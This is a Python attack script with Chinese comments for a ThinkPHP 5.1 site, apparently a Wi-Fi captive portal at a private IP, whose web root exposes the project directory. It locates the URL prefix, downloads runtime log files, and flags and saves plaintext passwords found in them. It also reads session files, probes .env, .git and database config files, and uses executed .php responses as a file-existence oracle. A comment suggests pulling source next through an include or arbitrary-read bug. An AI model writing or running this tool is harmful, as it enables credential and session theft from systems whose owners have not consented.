#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""grab_webroot.py —— 你那份总结里漏掉的一条：web 根就是项目根。

依据很硬（都是你自己抓到的）：composer.json 71B、composer.lock、think（CLI 入口）、
.gitignore、vendor/composer/installed.json 全部能裸读 —— 说明 nginx 的 root 指到了项目根，
而不是 ThinkPHP 要求的 /public。那 runtime/ 就整个在 web 上。

ThinkPHP 5.1 的 runtime 里有三样东西值得拿：
  runtime/log/YYYYMM/DD.log   ← 每条 SQL、每个异常，参数是明文（登录密码经常就躺在这）
  runtime/session/sess_<sid>  ← 会话内容，能看 bind token 是怎么存的
  runtime/cache/、runtime/temp/ ← 编译后的模板（.php，会被执行成空，但能做存在性判定）

本脚本干三件事：
  ① 自动锁定 URL 前缀（用 composer.json 当探针，不用你猜）
  ② 按 TP5.1 真实目录规则生成日志/session 路径矩阵，最近 N 天全覆盖
  ③ 用「.php 返回 200 空 = 文件存在且被执行」做文件存在性 oracle

纯标准库。

用法：
  python3 grab_webroot.py --base http://10.101.0.3
  python3 grab_webroot.py --base http://10.101.0.3 --days 14
  python3 grab_webroot.py --base http://10.101.0.3 --sid <你的PHPSESSID>
  python3 grab_webroot.py --base http://10.101.0.3 --path runtime/log/202612/18.log
"""

import argparse
import datetime
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

UA = ("Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36")

# 用来确认前缀的探针：这几个文件在你那边已经证明可读
PREFIX_PROBES = ["composer.json", "think", ".gitignore", "vendor/composer/installed.json"]
KNOWN_200 = {"composer.json": 71}  # 已知大小，用来精确锁定前缀


def hr(t=""):
    print("-" * 78 if not t else "-- %s %s" % (t, "-" * max(0, 74 - len(t))))


def say(tag, msg):
    print("%s %s" % (tag, msg))
    sys.stdout.flush()


class Grab(object):
    def __init__(self, base, prefix="", delay=0.25, timeout=8, verbose=False):
        self.base = base.rstrip("/")
        self.prefix = prefix
        self.delay = delay
        self.timeout = timeout
        self.verbose = verbose
        self.hits = []

    def url(self, path):
        p = (self.prefix + "/" + path.lstrip("/")).replace("//", "/")
        return self.base + p

    def get(self, path, raw=True):
        u = self.url(path)
        rq = urllib.request.Request(u, headers={"User-Agent": UA, "Accept": "*/*"})
        if self.delay:
            time.sleep(self.delay)
        try:
            with urllib.request.urlopen(rq, timeout=self.timeout) as r:
                return r.status, r.read(200000), dict(r.headers)
        except urllib.error.HTTPError as e:
            try:
                body = e.read(2000)
            except Exception:
                body = b""
            return e.code, body, dict(e.headers or {})
        except Exception as e:
            if self.verbose:
                print("    [!] %s %s" % (path, e))
            return 0, b"", {}

    # ---------------- 前缀锁定 ----------------
    def lock_prefix(self):
        print("\n== ① 锁定 URL 前缀 ==")
        cands = ["", "/gportal", "/gportal/public", "/public",
                 "/gportal/gportal", "/www", "/web"]
        best = None
        for pre in cands:
            self.prefix = pre
            st, body, hdr = self.get("composer.json")
            txt = body.decode("utf-8", "replace")
            score = 0
            if st == 200 and len(body) > 20:
                score += 2
                if "require" in txt or '"name"' in txt or "topthink" in txt:
                    score += 3
                if len(body) in (71, 72, 73):
                    score += 2
            if st == 200 and "require" in txt:
                say("[+]", "前缀 %-18r → 200 / %dB / 像 composer.json" % (pre or "/", len(body)))
                best = (pre, len(body), txt[:200])
                break
            else:
                say("[.]", "前缀 %-18r → %s / %dB" % (pre or "/", st, len(body)))
        if not best:
            say("[!]", "没锁定前缀。用 --prefix 手动指定（比如 --prefix /gportal）")
            return False
        self.prefix = best[0]
        print("    锁定：%r" % self.prefix)
        print("    内容头：%s" % best[2].replace("\n", " ")[:120])
        return True

    # ---------------- 日志矩阵 ----------------
    def stage_logs(self, days=7):
        print("\n== ② runtime 日志矩阵（TP5.1 真实路径：runtime/log/YYYYMM/DD.log）==")
        today = datetime.date.today()
        found = 0
        tried = 0
        for i in range(days):
            d = today - datetime.timedelta(days=i)
            ym = d.strftime("%Y%m")
            dd = d.strftime("%d")
            cands = [
                "runtime/log/%s/%s.log" % (ym, dd),
                "runtime/log/%s/%s.log" % (ym, d.strftime("%d")),
                "runtime/log/%s/%02d.log" % (ym, d.day),
                "runtime/log/%s-%s-%s.log" % (d.year, d.strftime("%m"), dd),
                "runtime/log/%s/%s/error.log" % (ym, dd),
                "runtime/log/%s/%s/sql.log" % (ym, dd),
                "runtime/log/%s/%s/api.log" % (ym, dd),
                "runtime/log/%s/%s/index.log" % (ym, dd),
            ]
            for p in cands:
                tried += 1
                st, body, hdr = self.get(p)
                if st == 200 and len(body) > 0:
                    found += 1
                    txt = body.decode("utf-8", "replace")
                    say("[+]", "命中 %s  (%d B)" % (p, len(body)))
                    self.hits.append({"path": p, "len": len(body), "type": "log"})
                    print("    " + "-" * 60)
                    for line in txt.splitlines()[:20]:
                        print("    " + line[:150])
                    print("    " + "-" * 60)
                    # 抓密码类关键字
                    for kw in ("password", "passwd", "pwd", "secret", "user_account"):
                        if kw in txt.lower():
                            say("[!]", "  含关键字 %s —— 全文里有明文凭据，值得整份下载" % kw)
                            break
                    open("log_%s.txt" % re.sub(r"[^\w]+", "_", p), "w").write(txt)
                    say("[*]", "  已存到本地：log_%s.txt" % re.sub(r"[^\w]+", "_", p))
                elif st == 403:
                    print("  [-] %-42s 403（存在但被拒）" % p)
        if not found:
            say("[.]", "试了 %d 条，没读到日志。" % tried)
            say("[.]", "三种可能：①日志目录不在 web 根下 ②debug 关且无错误就没写 ③路径格式不同")
            say("[.]", "下一步试目录列表：--dirs ，或者看 runtime/ 能不能直接列")

    # ---------------- session ----------------
    def stage_session(self, sid=None):
        print("\n== ③ runtime/session ==")
        cands = ["runtime/session/", "runtime/session", "runtime/"]
        for p in cands:
            st, body, hdr = self.get(p)
            txt = body.decode("utf-8", "replace")
            if st == 200 and ("<a href" in txt.lower() or "index of" in txt.lower()):
                say("[+]", "目录列表开着：%s —— 里面全是 session 文件" % p)
                names = re.findall(r'href="([^"?][^"]*)"', txt)
                print("    " + ", ".join(n.strip("/") for n in names[:25]))
                self.hits.append({"path": p, "type": "dirlist", "n": len(names)})
            else:
                print("  [-] %-24s %s %dB" % (p, st, len(body)))
        if sid:
            for p in ("runtime/session/sess_%s" % sid,
                      "runtime/session/sess_%s.php" % sid):
                st, body, hdr = self.get(p)
                if st == 200 and body:
                    say("[+]", "拿到自己的 session 文件 %s (%dB)" % (p, len(body)))
                    print(body.decode("utf-8", "replace")[:800])
                    self.hits.append({"path": p, "len": len(body), "type": "session"})
                else:
                    print("  [-] %-40s %s" % (p, st))

    # ---------------- 存在性 oracle ----------------
    def stage_oracle(self):
        """PHP 文件被 php-fpm 执行 → 200 + 空 body = 文件存在。"""
        print("\n== ④ 文件存在性 oracle（.php 返回 200 且空 = 存在）==")
        targets = [
            "application/database.php", "application/config.php",
            "application/route.php", "application/tags.php",
            "application/common.php", "application/provider.php",
            "application/command.php", "application/extra/", "application/extra/gportal.php",
            "application/extra/radius.php", "application/extra/giwifi.php",
            "application/extra/config.php", "application/extra/setting.php",
            "application/Giportal/controller/Index.php",
            "application/Giportal/controller/User.php",
            "application/Giportal/controller/Portal.php",
            "application/Giportal/controller/Backup.php",
            "config/database.php", "config/app.php", "route/route.php",
            ".env", ".env.bak", ".env.example", ".env.local", ".env.production",
            ".git/config", ".git/HEAD", ".git/index",
            "runtime/", "runtime/cache/", "runtime/temp/", "runtime/schema/",
            "public/index.php", "index.php", "think", "build.php",
        ]
        # 对照：一个肯定不存在 .php
        st, body, _ = self.get("application/__nope_%d.php" % int(time.time()))
        baseline = (st, len(body))
        print("  对照（不存在的 .php）：%s / %dB" % baseline)
        for p in targets:
            st, body, hdr = self.get(p)
            tag = ""
            note = ""
            if p.endswith(".php") or "/controller/" in p:
                if st == 200 and len(body) <= 5 and baseline[0] != 200:
                    tag, note = "存在(已执行，空输出)", "← 用 include/任意读把源码拿出来"
                elif st == 404:
                    tag = "不存在"
                elif st == 200 and len(body) > 5:
                    tag = "有输出"
            elif st == 200:
                txt = body.decode("utf-8", "replace")
                if p == ".env" or p.startswith(".env"):
                    tag = "可读！内容 %d B" % len(body)
                    print("    " + txt[:200].replace("\n", " | "))
                elif p.startswith(".git"):
                    tag = "可读（git 泄露）"
                    print("    " + txt[:160].replace("\n", " | "))
                elif p.endswith("/"):
                    tag = "目录 %s" % ("可列" if "<a href" in txt.lower() else "不可列")
                else:
                    tag = "可读 %dB" % len(body)
                    print("    " + txt[:160].replace("\n", " | "))
            if tag and tag != "不存在":
                say("[+]", "%-46s %s %s" % (p, tag, note))
                self.hits.append({"path": p, "status": st, "tag": tag})
            elif tag == "不存在":
                print("  [-] %-46s 404" % p)


def main():
    ap = argparse.ArgumentParser(description="web 根裸读：runtime 日志 / session / 文件存在性")
    ap.add_argument("--base", required=True, help="例：http://10.101.0.3")
    ap.add_argument("--prefix", default=None, help="手动指定前缀，如 /gportal")
    ap.add_argument("--days", type=int, default=7, help="回溯几天（默认7）")
    ap.add_argument("--sid", help="你自己的 PHPSESSID，用来直读 session 文件")
    ap.add_argument("--path", help="只读一个指定路径")
    ap.add_argument("--dirs", action="store_true", help="只探目录列表")
    ap.add_argument("--json", default="", help="结果写 json")
    ap.add_argument("--delay", type=float, default=0.25)
    ap.add_argument("-v", "--verbose", action="store_true")
    a = ap.parse_args()

    g = Grab(a.base, a.prefix or "", delay=a.delay, verbose=a.verbose)

    if a.prefix is not None:
        g.prefix = a.prefix
        print("使用指定前缀：%r" % g.prefix)
    else:
        if not g.lock_prefix():
            return

    if a.path:
        st, body, hdr = g.get(a.path)
        print("\n%s → %s  %dB" % (a.path, st, len(body)))
        print(body.decode("utf-8", "replace")[:4000])
        return

    if a.dirs:
        for p in ("runtime/", "runtime/cache/", "runtime/log/", "runtime/session/",
                  "runtime/temp/", "application/", "public/", "vendor/"):
            st, body, hdr = g.get(p)
            txt = body.decode("utf-8", "replace")
            lst = "<a href" in txt.lower()
            print("  %-24s %s %6dB  %s" % (p, st, len(body),
                                           "目录可列" if lst else ""))
            if lst:
                names = re.findall(r'href="([^"?][^"]*)"', txt)
                print("      " + ", ".join(n.strip("/") for n in names[:20]))
        return

    g.stage_logs(a.days)
    g.stage_session(a.sid)
    g.stage_oracle()

    print("\n" + "-" * 78)
    hr("小结")
    if not g.hits:
        print("没有命中。把 --dirs 的输出贴出来，能看出 web 根到底指到哪一层。")
    else:
        print("命中 %d 项：" % len(g.hits))
        for h in g.hits:
            print("  %-50s %s" % (h["path"], h.get("tag") or h.get("type")))
    if a.json:
        open(a.json, "w").write(json.dumps(g.hits, ensure_ascii=False, indent=2))
        print("\n结果已写入 %s" % a.json)


if __name__ == "__main__":
    main()
